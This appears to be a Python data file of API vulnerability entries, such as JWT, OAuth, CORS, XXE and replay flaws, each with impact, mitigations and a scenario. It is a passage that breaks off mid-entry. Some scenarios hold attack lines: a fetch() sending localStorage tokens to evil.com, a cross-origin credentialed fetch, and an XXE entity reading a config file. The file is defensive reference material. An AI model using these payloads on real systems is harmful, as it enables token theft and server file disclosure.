API_EXTENDED2_VULNS = [

    # ── Authentication / Token Basics ─────────────────────────────────────────
    {
        "slug": "api-basic-auth-over-http",
        "title": "HTTP Basic Authentication over Plaintext HTTP",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api"],
        "description": (
            "HTTP Basic Authentication transmits the username:password pair as a base64-encoded value in "
            "the Authorization header. Base64 is encoding, not encryption — it is trivially reversible. "
            "When Basic Auth is used over plain HTTP, every credential is transmitted in effectively "
            "plaintext on every request, exposing them to network sniffing, proxy logs, and intermediary "
            "caches. Even over HTTPS, Basic Auth sends credentials with every single request, providing "
            "a much larger window of exposure than session-based authentication."
        ),
        "impact": (
            "Network attackers in MITM positions, on shared Wi-Fi, or with access to network logging "
            "infrastructure can recover Basic Auth credentials trivially. With most users reusing "
            "passwords, a single intercepted credential often unlocks multiple services. Many internal "
            "APIs and legacy SOAP services still rely on Basic Auth without HTTPS enforcement, exposing "
            "them to insider threats."
        ),
        "mitigations": [
            "Never use HTTP Basic Authentication over plain HTTP — enforce TLS strictly",
            "Replace Basic Auth with token-based authentication (OAuth 2.0, JWT bearer tokens)",
            "If Basic Auth must be used, restrict to internal networks with mTLS-protected channels",
            "Implement HSTS with preload to prevent any HTTP fallback",
            "Audit and monitor for Basic Auth credentials in HTTP-only access logs",
        ],
        "cwe_ids": ["CWE-319", "CWE-522"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A legacy internal monitoring API at http://monitoring.corp.local/api uses Basic Auth. "
            "An attacker who joined the corporate Wi-Fi (BYOD device) runs Wireshark and within an hour "
            "captures Basic Auth credentials for 14 services, including admin accounts on monitoring, "
            "Jenkins, and an internal SOAP billing API."
        ),
        "references": [
            "https://datatracker.ietf.org/doc/html/rfc7617",
        ],
        "tags": ["basic-auth", "plaintext", "credential-exposure", "api"],
    },
    {
        "slug": "api-jwt-not-expiring",
        "title": "JWT with No Expiration / Excessively Long Expiration",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api"],
        "description": (
            "JWT tokens issued without an `exp` claim, or with very long expirations (years, decades), "
            "remain valid indefinitely. Since JWTs are stateless and typically not tracked server-side, "
            "there is no way to revoke them once issued — short of rotating the signing key (which "
            "invalidates all tokens). A captured long-lived JWT grants permanent access to the user's "
            "account, even after password changes, role changes, or account deletion. This anti-pattern "
            "is common in mobile apps trying to avoid frequent re-authentication."
        ),
        "impact": (
            "A compromised long-lived JWT enables persistent unauthorized access. Even after the user "
            "changes their password or the account is deleted, the JWT remains valid. Attackers can "
            "exfiltrate tokens via malware or device theft and retain access for years. Compliance "
            "violations (GDPR right-to-be-forgotten) arise when deleted users' tokens still grant access."
        ),
        "mitigations": [
            "Set short expirations (15 minutes typical, 1 hour max) for access tokens",
            "Use refresh tokens with rotation and revocation support for long-lived access",
            "Maintain a server-side token version per user; include it in JWT and validate on each request",
            "For high-value applications, use opaque session IDs backed by a server-side session store",
            "Implement token denylist (Redis) for explicit revocation events",
        ],
        "cwe_ids": ["CWE-613", "CWE-287"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A mobile banking API issues JWTs with exp=10 years to avoid login frustration. A user's phone "
            "is stolen 6 months later. The token, extracted from device storage, remains valid for 9.5 more "
            "years — even after the user changes their password and reports the device stolen."
        ),
        "references": [
            "https://datatracker.ietf.org/doc/html/rfc7519",
        ],
        "tags": ["jwt", "expiration", "session", "api"],
    },
    {
        "slug": "api-jwt-secret-disclosure",
        "title": "JWT Weak / Disclosed HMAC Secret",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["api"],
        "description": (
            "JWTs signed with HMAC algorithms (HS256, HS384, HS512) rely on a shared secret known only "
            "to the server. Common weaknesses include: secrets that are short or use words from common "
            "wordlists (cracked offline in seconds with hashcat mode 16500), default secrets from tutorials "
            "(`secret`, `your-256-bit-secret`), secrets committed to public repositories or container "
            "images, and secrets exposed in error messages or stack traces. Tools like jwt_tool and john "
            "the ripper enable rapid offline cracking."
        ),
        "impact": (
            "A cracked or disclosed JWT signing secret allows the attacker to forge valid tokens for "
            "any user, with any claims, and any expiration. This is complete authentication bypass "
            "and is fully silent — the server cannot distinguish forged tokens from legitimate ones. "
            "Recovery requires rotating the secret, invalidating all current sessions and disrupting "
            "every user."
        ),
        "mitigations": [
            "Generate signing secrets with at least 256 bits of cryptographic entropy",
            "Store secrets in a secrets manager (Vault, AWS Secrets Manager); never in code",
            "Use asymmetric algorithms (RS256, ES256) so only the signing service holds the private key",
            "Rotate signing secrets periodically and immediately upon suspected compromise",
            "Scan repositories and container images for JWT secrets using GitGuardian, TruffleHog",
        ],
        "cwe_ids": ["CWE-321", "CWE-330"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A development team uses `secret123` as the JWT HMAC secret in code; it persists into "
            "production. A researcher captures a JWT, runs hashcat -m 16500 against a 1MB wordlist, "
            "and recovers the secret in 0.4 seconds. They forge a token with role='admin' and gain "
            "full administrative access without authentication."
        ),
        "references": [
            "https://github.com/ticarpi/jwt_tool",
        ],
        "tags": ["jwt", "hmac", "secret", "cracking", "api"],
    },
    {
        "slug": "api-token-in-localstorage",
        "title": "Authentication Tokens in Browser localStorage",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api", "web", "browser"],
        "description": (
            "Storing access tokens (JWTs, OAuth tokens, API keys) in browser localStorage or sessionStorage "
            "exposes them to JavaScript-readable attacks. Any XSS vulnerability in the application — even "
            "in a third-party script, ad network, or analytics tag — can read these tokens and exfiltrate "
            "them. Unlike HttpOnly cookies, localStorage is fully accessible to JavaScript by design. "
            "This is a common pattern in single-page applications (SPAs) using JWT-based authentication."
        ),
        "impact": (
            "A single XSS or supply chain compromise (npm package, CDN script, third-party widget) can "
            "harvest tokens from every active user's localStorage. Tokens persist across browser tabs "
            "and survive the browser session unless explicitly cleared, providing a wide capture window. "
            "Exfiltrated tokens enable account takeover and persistent API access."
        ),
        "mitigations": [
            "Store authentication tokens in HttpOnly, Secure, SameSite=Strict cookies",
            "Use the BFF (Backend-for-Frontend) pattern: SPA talks to a same-origin BFF that holds tokens server-side",
            "If localStorage must be used, implement strict CSP, SRI, and aggressive XSS prevention",
            "Use short token TTLs and silent token refresh via secure cookies",
            "Audit all third-party scripts and tags for trustworthiness; minimize their use on authenticated pages",
        ],
        "cwe_ids": ["CWE-922", "CWE-79"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A SPA stores JWTs in localStorage. A compromised npm package included in the build adds: "
            "fetch('//evil.com', {method:'POST', body: JSON.stringify(localStorage)}). Within 24 hours "
            "of release, tokens for 12,000 active users are exfiltrated, enabling persistent account "
            "access until manual key rotation."
        ),
        "references": [
            "https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html",
        ],
        "tags": ["localstorage", "jwt", "xss", "browser", "api"],
    },

    # ── OAuth / OIDC ──────────────────────────────────────────────────────────
    {
        "slug": "oauth-implicit-flow-deprecated",
        "title": "OAuth 2.0 Implicit Flow Still in Use",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api", "web"],
        "description": (
            "OAuth 2.0 Implicit Flow (response_type=token) returns the access token directly in the "
            "URL fragment after authorization. This was originally designed for browser-based clients "
            "that couldn't securely store a client secret, but it has been deprecated by the OAuth 2.1 "
            "specification due to numerous security weaknesses: tokens visible in browser history and "
            "logs, no token refresh capability, susceptibility to token leakage via Referer headers and "
            "open redirects, and difficulty applying PKCE or similar protections."
        ),
        "impact": (
            "Implicit flow exposes tokens to multiple leakage vectors: browser history, JavaScript-accessible "
            "URL fragments, Referer headers when navigating to other resources, and shared device access. "
            "Stolen access tokens cannot be revoked individually (no introspection in implicit flow) and "
            "cannot be refreshed, leading to either short-lived tokens with poor UX or long-lived tokens "
            "with high exposure."
        ),
        "mitigations": [
            "Migrate to Authorization Code flow with PKCE (the OAuth 2.1 recommended approach)",
            "Use response_type=code with PKCE in all SPAs and mobile apps",
            "Configure OAuth servers to refuse implicit flow requests for new clients",
            "Audit existing OAuth clients and migrate them to PKCE-enhanced flows",
            "Use short access token lifetimes regardless of flow choice",
        ],
        "cwe_ids": ["CWE-200", "CWE-330"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A SPA uses implicit flow and receives access tokens in URL fragments. A user navigates "
            "from the post-authentication page to a third-party site whose page loads an analytics "
            "script. The Referer header (containing the fragment in older browsers) leaks the token "
            "to the analytics provider's logs."
        ),
        "references": [
            "https://oauth.net/2/grant-types/implicit/",
        ],
        "tags": ["oauth", "implicit-flow", "deprecated", "api"],
    },
    {
        "slug": "oauth-no-pkce",
        "title": "OAuth Authorization Code Flow Without PKCE",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api", "web", "mobile"],
        "description": (
            "The OAuth 2.0 Authorization Code flow uses an intermediate authorization code that the "
            "client exchanges for an access token. Without PKCE (Proof Key for Code Exchange), an "
            "intercepted authorization code can be redeemed for a token by anyone who possesses it. "
            "Public clients (mobile apps, SPAs) without a confidential client secret are particularly "
            "vulnerable: an attacker who captures the redirect (via a malicious app registering the "
            "same custom URL scheme, or a man-in-the-middle on the redirect) can exchange the code "
            "for tokens."
        ),
        "impact": (
            "Authorization code interception attacks lead to full account takeover when PKCE is not "
            "used. On mobile, malicious apps registering OAuth redirect schemes can hijack codes; "
            "on web, browser extensions or open redirects can leak codes. PKCE binds the code "
            "exchange to a per-flow secret, eliminating this entire attack class."
        ),
        "mitigations": [
            "Use PKCE for all OAuth flows from public clients (mobile apps, SPAs, native apps)",
            "Use code_challenge_method=S256 (SHA-256), not 'plain'",
            "Reject authorization code requests without code_challenge at the OAuth server",
            "Use HTTPS-based universal links/app links for OAuth redirects on mobile",
            "Use short authorization code TTLs (under 60 seconds) to limit interception value",
        ],
        "cwe_ids": ["CWE-287", "CWE-294"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A mobile app uses OAuth code flow without PKCE, with redirect URI myapp://callback. "
            "A malicious app on the same device also registers myapp://. When the user logs in, the "
            "OS routes the code to the malicious app. The malicious app exchanges the code for tokens "
            "and gains permanent access to the user's account."
        ),
        "references": [
            "https://datatracker.ietf.org/doc/html/rfc7636",
        ],
        "tags": ["oauth", "pkce", "code-interception", "api", "mobile"],
    },
    {
        "slug": "openid-id-token-validation",
        "title": "OpenID Connect ID Token Validation Failures",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["api"],
        "description": (
            "OpenID Connect (OIDC) ID tokens are JWTs issued by the identity provider that prove the "
            "user's identity to a relying party. Vulnerable validators may skip critical checks: "
            "verifying the signature against the IdP's published JWKS, validating the iss (issuer) "
            "claim, validating the aud (audience) matches the relying party's client_id, validating "
            "the exp (expiration), and validating the nonce against the original request. Any skipped "
            "check enables token forgery or cross-tenant impersonation."
        ),
        "impact": (
            "Insufficient ID token validation enables impersonation: a token issued by the same IdP "
            "for a different application (audience mismatch) can be used to log into the relying party "
            "as the impersonated user. In multi-tenant scenarios, tenant boundaries can be crossed. "
            "Without signature verification, anyone can forge identity claims completely."
        ),
        "mitigations": [
            "Always verify ID token signature against the IdP's JWKS endpoint",
            "Validate iss matches the expected IdP issuer URL exactly",
            "Validate aud matches the relying party's client_id",
            "Validate exp is in the future and iat is recent",
            "Validate nonce matches the value sent in the authorization request",
            "Use a vetted OIDC client library (oauthlib, openid-client, AppAuth) instead of implementing manually",
        ],
        "cwe_ids": ["CWE-347", "CWE-345"],
        "owasp_refs": ["API2:2023"],
        "cve_ids": [],
        "scenario": (
            "A SaaS app accepts Google ID tokens but doesn't validate the aud claim. An attacker "
            "creates a Google OAuth client for their own app, gets a Google ID token for the victim "
            "(if they sign in to the attacker's app), and submits that token to the SaaS app — "
            "logging in as the victim because the SaaS only checked iss=accounts.google.com."
        ),
        "references": [
            "https://openid.net/specs/openid-connect-core-1_0.html#IDTokenValidation",
        ],
        "tags": ["oidc", "id-token", "validation", "api", "authentication"],
    },

    # ── REST / API Design ─────────────────────────────────────────────────────
    {
        "slug": "api-cors-misconfiguration",
        "title": "API CORS Misconfiguration with Credentials",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api", "web"],
        "description": (
            "CORS (Cross-Origin Resource Sharing) misconfigurations on APIs are critical when combined "
            "with Access-Control-Allow-Credentials: true. Insecure patterns include: reflecting the "
            "request Origin header into Access-Control-Allow-Origin, allowing null origins, allowing "
            "all subdomains via wildcard regex, or allowing user-influenced subdomain takeover targets. "
            "When credentials are allowed, malicious origins can read authenticated API responses, "
            "effectively bypassing the same-origin policy."
        ),
        "impact": (
            "An attacker page can issue authenticated API requests to the target and read the responses, "
            "exfiltrating private user data, account information, and authentication-protected content. "
            "Combined with subdomain takeover, an attacker can host their malicious page on a 'trusted' "
            "subdomain to bypass even strict origin checks."
        ),
        "mitigations": [
            "Never use Access-Control-Allow-Origin: * with Access-Control-Allow-Credentials: true",
            "Maintain a strict allowlist of permitted origins; reject anything not on the list",
            "Avoid reflecting the Origin header without validation",
            "Reject the `null` origin which is sent by sandboxed iframes and file:// pages",
            "Audit subdomain CNAMEs and dangling DNS to prevent subdomain takeover bypass",
        ],
        "cwe_ids": ["CWE-942", "CWE-346"],
        "owasp_refs": ["API8:2023"],
        "cve_ids": [],
        "scenario": (
            "An API echoes the Origin header into Access-Control-Allow-Origin and sets Allow-Credentials: true. "
            "An attacker hosts a page on evil.com that sends fetch('https://api.target.com/me', {credentials:'include'}). "
            "When a logged-in target user visits evil.com, the browser sends their session cookie, the API "
            "responds with their PII, and evil.com reads the response."
        ),
        "references": [
            "https://portswigger.net/web-security/cors",
        ],
        "tags": ["cors", "api", "credentials", "browser"],
    },
    {
        "slug": "api-no-input-length-limits",
        "title": "API Without Input Length / Size Limits",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api"],
        "description": (
            "APIs that accept input without enforcing maximum length, payload size, or array element count "
            "are vulnerable to resource exhaustion attacks and second-order vulnerabilities. A single "
            "100MB JSON payload can exhaust server memory; a 50,000-element array can cause O(n²) "
            "downstream operations to consume all CPU. Beyond DoS, oversize inputs can trigger buffer "
            "overflows in native libraries, exhaust database storage, or amplify regex DoS (ReDoS) attacks."
        ),
        "impact": (
            "Lack of size limits enables application-layer DoS with very low attacker effort: a few "
            "large requests can degrade service for all users. In serverless environments, oversize "
            "inputs increase per-invocation costs. In monolithic deployments, OOM kills crash the entire "
            "application. Database fields that grow unbounded enable storage cost amplification attacks."
        ),
        "mitigations": [
            "Enforce maximum request body size at the API gateway or web server (e.g., 1MB default)",
            "Enforce per-field length limits in API schema validation (e.g., 1000 characters for free-text fields)",
            "Limit array element counts in API request bodies (e.g., max 100 items per array)",
            "Use streaming parsers for large legitimate uploads instead of loading entire payload in memory",
            "Apply ReDoS-safe regex libraries (RE2) for any user input regex matching",
        ],
        "cwe_ids": ["CWE-770", "CWE-400"],
        "owasp_refs": ["API4:2023"],
        "cve_ids": [],
        "scenario": (
            "An API accepts JSON product reviews with no length limit on the comment field. An attacker "
            "submits 1000 reviews, each with a 5MB comment. The database grows by 5GB; the search index "
            "rebuild takes 8 hours; full-text queries time out for all users."
        ),
        "references": [
            "https://owasp.org/API-Security/editions/2023/en/0xa4-unrestricted-resource-consumption/",
        ],
        "tags": ["resource-exhaustion", "input-validation", "dos", "api"],
    },
    {
        "slug": "api-insecure-pagination",
        "title": "Insecure Pagination Allowing Mass Data Extraction",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api"],
        "description": (
            "API pagination implementations that accept user-controlled page_size or limit parameters "
            "without enforcing maximum values allow attackers to request enormous result sets in single "
            "requests. Combined with weak rate limiting, this enables full database extraction in minutes. "
            "Even with per-request limits, applications often fail to limit total cumulative pagination "
            "depth, allowing an attacker to walk through every record by iterating offset/page parameters."
        ),
        "impact": (
            "Attackers can exfiltrate complete datasets — user lists, product catalogs, transaction "
            "histories — at high speed. Even when individual records require authentication, mass "
            "extraction enables competitive intelligence, identity theft preparation, and account "
            "enumeration for downstream attacks. Database performance degrades during extraction, "
            "affecting other users."
        ),
        "mitigations": [
            "Enforce server-side maximum page_size (typically 100-200 items)",
            "Use cursor-based pagination instead of offset-based to prevent deep enumeration",
            "Rate-limit pagination requests independently from regular API calls",
            "Implement per-user and per-IP daily quotas on total records returned",
            "Detect and alert on pagination patterns indicative of mass extraction",
        ],
        "cwe_ids": ["CWE-770", "CWE-799"],
        "owasp_refs": ["API4:2023"],
        "cve_ids": [],
        "scenario": (
            "A B2B SaaS API supports /api/customers?page_size=N with no maximum. An employee at a "
            "competitor uses their valid trial account to request /api/customers?page_size=100000, "
            "extracting the entire customer database in a single request — including all customer "
            "names, contact emails, and contract values."
        ),
        "references": [
            "https://owasp.org/API-Security/editions/2023/en/0xa4-unrestricted-resource-consumption/",
        ],
        "tags": ["pagination", "data-extraction", "api"],
    },

    # ── Specific REST issues ──────────────────────────────────────────────────
    {
        "slug": "api-id-prediction",
        "title": "Predictable / Sequential Resource Identifiers",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api"],
        "description": (
            "APIs that use sequential integer IDs (1, 2, 3, ...) for resource identifiers reveal both "
            "the existence and total count of resources to anyone who can access them. Beyond enabling "
            "BOLA/IDOR enumeration, sequential IDs leak business intelligence: registration counts can "
            "be tracked over time, customer growth can be inferred, and order volumes can be measured. "
            "Even when authorization is properly enforced, the inferential information leak is a privacy "
            "concern — particularly under GDPR/CCPA's data minimization principles."
        ),
        "impact": (
            "Attackers can enumerate the user space, count active users, and target the most recently "
            "registered (often less hardened) accounts. Competitors can infer business growth metrics. "
            "Combined with any authorization weakness, sequential IDs make mass exploitation efficient. "
            "Public-facing IDs in URLs are particularly leaky."
        ),
        "mitigations": [
            "Use UUID v4 or other random identifiers in all public-facing APIs",
            "Maintain internal sequential IDs for database efficiency, but never expose them externally",
            "Use ULIDs or KSUIDs if some sortability is needed without exposing strict sequence",
            "Consider per-tenant or per-user namespaced IDs to prevent cross-account inference",
            "Audit existing public APIs for sequential ID exposure and migrate where possible",
        ],
        "cwe_ids": ["CWE-330", "CWE-200"],
        "owasp_refs": ["API1:2023"],
        "cve_ids": [],
        "scenario": (
            "A SaaS startup's API uses sequential customer IDs in URLs: /api/customers/12345. A "
            "competitor signs up, observes their assigned ID is 14000, and 30 days later observes a new "
            "account assigned ID 14087 — concluding the startup has only 87 new customers per month, "
            "much less than the public marketing implies."
        ),
        "references": [
            "https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/",
        ],
        "tags": ["sequential-id", "enumeration", "information-disclosure", "api"],
    },
    {
        "slug": "api-hpp-array-vs-string",
        "title": "API Parameter Type Confusion (Array Where String Expected)",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api"],
        "description": (
            "APIs that accept query string or form parameters often fail to validate that received values "
            "match the expected type. Sending the same parameter multiple times (?id=1&id=2) is interpreted "
            "differently by different frameworks: PHP takes the last value; Express returns an array; "
            "Spring may concatenate. When backend code assumes a string but receives an array, it can "
            "trigger crashes, type confusion bugs, query construction errors, or auth bypass. The MongoDB "
            "operator injection family (?username=admin&password[$ne]=) exploits this in querystring."
        ),
        "impact": (
            "Type confusion can bypass authentication checks (where a comparison expects a string but "
            "receives an array), cause server-side crashes leading to DoS, alter database query semantics, "
            "or trigger code paths the developer never anticipated. In strongly-typed languages with "
            "loose request parsing, runtime exceptions and 500-class errors are common."
        ),
        "mitigations": [
            "Explicitly type-check all input parameters; reject unexpected types early",
            "Use schema validation libraries (Joi, Zod, Pydantic) that enforce types at the boundary",
            "Never pass raw request input to database query operators",
            "Test API endpoints with type fuzzing (arrays where strings expected, objects where scalars expected)",
            "Audit framework default behavior for duplicate parameters",
        ],
        "cwe_ids": ["CWE-704", "CWE-20"],
        "owasp_refs": ["API6:2023"],
        "cve_ids": [],
        "scenario": (
            "A Node.js API endpoint validates: if (req.query.token === SECRET_TOKEN) { ... }. An attacker "
            "submits ?token[]=garbage. Express parses this as an array; the strict equality fails, but "
            "downstream code does (req.query.token || '').includes('admin') — which evaluates includes() "
            "on the array's coerced string value, leading to unexpected behavior."
        ),
        "references": [
            "https://owasp.org/API-Security/editions/2023/en/0xa6-unrestricted-access-to-sensitive-business-flows/",
        ],
        "tags": ["type-confusion", "input-validation", "api"],
    },
    {
        "slug": "api-soap-vulnerabilities",
        "title": "SOAP / WSDL Vulnerabilities",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api"],
        "description": (
            "SOAP services and their WSDL descriptors are prone to several classes of vulnerabilities: "
            "XML External Entity (XXE) injection in SOAP request parsing, XML Signature wrapping (XSW) "
            "attacks bypassing message integrity, WS-Security token replay, exposed WSDL endpoints "
            "leaking the full service contract, and verbose SOAP fault messages disclosing implementation "
            "details. Many enterprise SOAP services run unpatched on legacy Java EE, .NET WCF, or PHP "
            "stacks where these vulnerabilities are well-documented."
        ),
        "impact": (
            "SOAP service compromise often leads to significant data breaches: enterprise SOAP APIs "
            "typically front-end critical business data (financial transactions, customer records, "
            "inventory). XXE in SOAP can read server files and metadata. WSDL exposure provides "
            "attackers a complete attack surface map. XML signature wrapping enables authentication "
            "bypass that may go undetected in monitoring focused on REST."
        ),
        "mitigations": [
            "Disable XML external entity processing in SOAP request parsers",
            "Restrict WSDL access to authenticated/internal consumers only",
            "Implement WS-Security with strict message integrity verification (no XSW)",
            "Use generic SOAP fault messages in production; log details server-side only",
            "Migrate legacy SOAP services to modern REST/gRPC where feasible to reduce attack surface",
        ],
        "cwe_ids": ["CWE-611", "CWE-345"],
        "owasp_refs": ["API8:2023"],
        "cve_ids": [],
        "scenario": (
            "A B2B partner SOAP API at /services/PartnerService exposes its WSDL. An attacker discovers "
            "it via Google dorking, identifies an authentication SOAP method, sends an XXE payload in "
            "the Username field: <!DOCTYPE foo [<!ENTITY x SYSTEM \"file:///opt/app/config.properties\">]> "
            "and exfiltrates database credentials returned in the SOAP fault message."
        ),
        "references": [
            "https://owasp.org/www-community/vulnerabilities/Insecure_SOAP",
        ],
        "tags": ["soap", "wsdl", "xxe", "xsw", "api"],
    },
    {
        "slug": "api-content-negotiation-xml",
        "title": "API Content-Type Negotiation Allowing Unintended XML Parsing",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api"],
        "description": (
            "APIs that primarily accept JSON often retain the ability to accept XML via content "
            "negotiation (the framework checks the Content-Type header and dispatches to the appropriate "
            "parser). Even when developers believe their API is JSON-only, an attacker can send "
            "Content-Type: application/xml or text/xml with an XML body, triggering the framework's "
            "XML parser — which may have XXE protections disabled or use a vulnerable default. This "
            "class of finding is common in Spring, ASP.NET, and Rails APIs."
        ),
        "impact": (
            "Attackers convert a JSON-only API into an XXE attack vector by switching the Content-Type. "
            "Server file disclosure, SSRF to internal services, and in some cases RCE (via XML "
            "deserialization gadgets) become possible. Because the team didn't realize XML was accepted, "
            "the parser is often configured insecurely with external entity processing enabled."
        ),
        "mitigations": [
            "Explicitly disable XML content negotiation if the API is JSON-only",
            "If XML must be accepted, configure the parser to disable external entity processing",
            "Use a content-type allowlist at the API gateway, rejecting unsupported content types",
            "Audit framework configuration for enabled-by-default XML message converters",
            "Test all JSON APIs with XML payloads to discover unintended parsing paths",
        ],
        "cwe_ids": ["CWE-611", "CWE-1059"],
        "owasp_refs": ["API8:2023"],
        "cve_ids": [],
        "scenario": (
            "A Spring Boot REST API at /api/products is JSON-only by design. An attacker sends a request "
            "with Content-Type: application/xml and an XML body containing an XXE payload. Spring's "
            "Jaxb2 message converter (enabled by default) parses the XML with external entities "
            "enabled, returning the contents of /etc/passwd in the API response."
        ),
        "references": [
            "https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing",
        ],
        "tags": ["xxe", "content-type", "xml", "api", "spring"],
    },
    {
        "slug": "api-error-info-disclosure",
        "title": "Verbose API Error Messages Leaking Implementation Details",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Low",
        "platform_tags": ["api"],
        "description": (
            "API error responses that include stack traces, internal exception messages, database "
            "errors, file paths, or framework version information leak valuable reconnaissance data. "
            "Common patterns: returning the full exception message in the response body for 500 errors, "
            "including SQL syntax errors verbatim, exposing ORM queries, and returning environment "
            "variables in development-mode error pages. This is the API equivalent of verbose error "
            "messages in web applications and equally damaging."
        ),
        "impact": (
            "Leaked error data accelerates targeted exploitation: knowing the exact framework, ORM, and "
            "database brand version enables attackers to choose appropriate payloads. SQL error messages "
            "leak schema information useful for blind SQL injection. Stack traces have been observed to "
            "include API keys (when keys appear in the request being processed when the error occurred)."
        ),
        "mitigations": [
            "Return generic error messages to API consumers; log full details server-side",
            "Use a global exception handler that maps exceptions to safe error responses",
            "Disable framework debug modes in production (Spring profile, Django DEBUG, Express NODE_ENV)",
            "Strip stack traces, file paths, and internal IDs from all error responses",
            "Test API error responses with malformed input, invalid auth, and edge cases to check verbosity",
        ],
        "cwe_ids": ["CWE-209", "CWE-200"],
        "owasp_refs": ["API8:2023"],
        "cve_ids": [],
        "scenario": (
            "An API endpoint returns 500 errors with full Java stack traces including: "
            "'PSQLException: ERROR: column users.email_v2 does not exist'. The attacker now knows "
            "PostgreSQL is the database, learns the schema is being migrated (email_v2), and uses "
            "this for targeted SQL injection probes."
        ),
        "references": [
            "https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/",
        ],
        "tags": ["error-handling", "information-disclosure", "api"],
    },
    {
        "slug": "api-no-tls-internal",
        "title": "Internal Service-to-Service APIs Without TLS",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api"],
        "description": (
            "Internal APIs between microservices, between application servers and databases, or between "
            "backend services and message queues are frequently deployed without TLS under the assumption "
            "that 'internal network is trusted'. This assumption fails in cloud environments (shared VPC "
            "with other tenants), in case of insider threats, when a single host is compromised allowing "
            "lateral sniffing, or with misconfigured network segmentation. Sensitive data — credentials, "
            "PII, business records — flows in plaintext."
        ),
        "impact": (
            "An attacker with any foothold in the internal network can passively capture all unencrypted "
            "service-to-service traffic. In Kubernetes clusters, a compromised pod can sniff intra-cluster "
            "traffic on the same node. Database credentials, JWT secrets, and session tokens flowing "
            "in plaintext between services enable rapid lateral movement and data exfiltration."
        ),
        "mitigations": [
            "Enforce TLS for all service-to-service communication, including within VPCs",
            "Use a service mesh (Istio, Linkerd) for automatic mTLS between microservices",
            "Encrypt database and message queue connections (require_ssl on PostgreSQL, etc.)",
            "Adopt a zero-trust network architecture where TLS is required regardless of network position",
            "Audit cluster network policies and enforce mTLS at the data plane layer",
        ],
        "cwe_ids": ["CWE-319"],
        "owasp_refs": ["API2:2023", "API8:2023"],
        "cve_ids": [],
        "scenario": (
            "A microservice in a Kubernetes cluster makes plaintext HTTP calls to an internal user "
            "service. An attacker compromises a separate, less-critical pod via an unrelated CVE, "
            "uses tcpdump to sniff intra-cluster traffic on the node, and captures the user service's "
            "JWT signing secret in transit — enabling forgery of any user identity."
        ),
        "references": [
            "https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/",
        ],
        "tags": ["tls", "internal-api", "service-mesh", "api"],
    },
    {
        "slug": "api-replay-attack",
        "title": "API Replay Attack — No Idempotency / Nonce",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api"],
        "description": (
            "APIs that perform sensitive state-changing operations (payments, transfers, order placement) "
            "without idempotency keys or nonces are vulnerable to replay attacks. An attacker who captures "
            "a valid signed request (via MITM, log access, or browser DevTools) can resubmit it to repeat "
            "the operation. Even with HTTPS and authentication, the same signed request can be replayed "
            "until the access token expires. This is particularly dangerous for high-value operations "
            "where duplicates have real-world impact (double payments, duplicate orders)."
        ),
        "impact": (
            "Replay attacks enable duplicate transactions, repeat charges to customer cards, double "
            "redemption of promotional codes, and amplification of any state-changing operation. "
            "Operational disruption from incident response and refund processing is significant; "
            "in payment systems, replay attacks can result in direct financial fraud."
        ),
        "mitigations": [
            "Implement idempotency keys (Idempotency-Key header) for all state-changing operations",
            "Track recently-seen idempotency keys server-side (Redis with appropriate TTL)",
            "Include a nonce or request timestamp in signed API requests; reject old or repeated values",
            "Use sequence numbers per session for high-value APIs",
            "Monitor for repeated requests with identical bodies and alert on patterns",
        ],
        "cwe_ids": ["CWE-294", "CWE-345"],
        "owasp_refs": ["API4:2023"],
        "cve_ids": [],
        "scenario": (
            "A payment API at POST /api/transfers accepts {amount, to_account} with no idempotency "
            "support. An attacker captures a victim's $500 transfer request from compromised browser "
            "logs and replays it 20 times within an hour. The bank processes 21 transfers totaling "
            "$10,500 — refund processing requires manual intervention for each."
        ),
        "references": [
            "https://stripe.com/docs/api/idempotent_requests",
        ],
        "tags": ["replay-attack", "idempotency", "nonce", "api", "payment"],
    },
    {
        "slug": "api-bola-via-uuid-prediction",
        "title": "BOLA via UUID v1 Predictability",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api"],
        "description": (
            "UUID version 1 incorporates the host's MAC address and a timestamp into the identifier. "
            "Given access to one UUID v1 (e.g., from your own account), an attacker can predict UUIDs "
            "that other users may have been assigned at known times — particularly if the application "
            "creates UUIDs in close temporal proximity (signup processes, batch operations). This "
            "undermines the assumed unguessability of UUIDs and reintroduces enumeration risks. "
            "UUID v4 (random) does not have this weakness."
        ),
        "impact": (
            "When UUID v1 IDs are used as security boundaries (object IDs, password reset tokens, "
